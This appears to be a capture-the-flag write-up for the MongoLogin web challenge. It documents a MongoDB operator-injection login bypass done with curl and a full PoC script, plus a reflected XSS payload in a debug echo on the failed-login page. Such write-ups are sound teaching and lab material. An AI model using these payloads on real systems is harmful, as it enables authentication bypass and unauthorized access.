![cover](images/mongologin/cover.jpg)

## Overview

<strong>Difficulty:</strong> not listed (web challenge) | <strong>OS:</strong> Linux | <strong>Points:</strong> not listed

MongoLogin is an Express app backed by MongoDB. The challenge ships its source. The login handler does a raw findOne on the request body. That is the whole authentication check, so a MongoDB operator in the password field logs us in as admin. The source also has a smaller bug in the failed login page. We take the auth bypass first.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.x.x
PORT     STATE SERVICE
27590/tcp open  unknown
```

One HTTP port. The compose file maps 15343:3000, and the lab re-maps the container per spawn. This spawn landed on 27590. The root page is an Express app with a login form. It renders the flag only for an authenticated session.

## Source review

The challenge zip includes `login.js`. The login query passes both fields straight into MongoDB.

```bash
findOne({ username: req.body.username, password: req.body.password })
```

No type check. No string cast. If the password value is an object, MongoDB treats it as an operator expression. The classic payload is `{"$ne": "x"}`, which matches any password that is not the string x.

The parser order is the gotcha. `express.json()` is registered first, and `express.urlencoded({ extended: false })` comes after it. The urlencoded parser with extended:false does not build nested objects. A form body with `password[$ne]=x` keeps the key as the literal string `password[$ne]`, and the query fails. The JSON parser does build nested objects, so the same operator arrives as a real object.

## Foothold: NoSQL operator injection

We send the JSON body with the operator in the password field. The username is admin.

```bash
$ curl -s -X POST http://target:27590/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":"x"}}' -i
HTTP/1.1 302 Found
Set-Cookie: connect.sid=...
```

The query becomes `findOne({ username: "admin", password: { $ne: "x" } })`. It matches the admin record because the stored password value is not the string x. The app sets a session and redirects. We keep the cookie and request the root page.

```bash
$ curl -s -b cookie.txt http://target:27590/
nestcon{dbescape_5a8745c3db90}
```

The flag is the FLAG environment variable. It is rendered on the index page for the authenticated session. That is the challenge.

## Secondary bug: reflected XSS in the debug echo

The failed login page has a debug variable. It is written with an unescaped EJS tag, `<%- debug %>`, inside an HTML comment. The variable contains JSON.stringify of the user input. That is enough to break out of the comment. A username of:

```bash
--><svg/onload=alert(document.domain)>
```

closes the comment and opens an SVG element. The onload handler runs in the page origin. The session cookie is HttpOnly, so this is not session theft. The impact is same origin actions in the victim's browser. The login form also has no CSRF token, so a cross-site form can auto-POST the payload and carry the attack without a click. We did not need it for the flag, but it belongs in the report.

## Full PoC

```bash
#!/bin/bash
TARGET="${1:?usage: ./poc.sh <host:port>}"
curl -s -X POST "http://$TARGET/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":"x"}}' -i -c cookie.txt
curl -s -b cookie.txt "http://$TARGET/"
```

<strong>Download:</strong> [poc.sh](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/mongologin/poc.sh)

## Attack chain

```bash
nmap --> 27590/tcp Express
  |
  v
source zip --> login.js --> findOne(raw body)
  |
  v
express.json() parses nested objects
  |
  v
POST /login {"username":"admin","password":{"$ne":"x"}}
  |
  v
302 + connect.sid --> GET / --> FLAG env var
  |
  v
nestcon{dbescape_5a8745c3db90}

side path: failed login --> unescaped debug echo --> reflected XSS
```
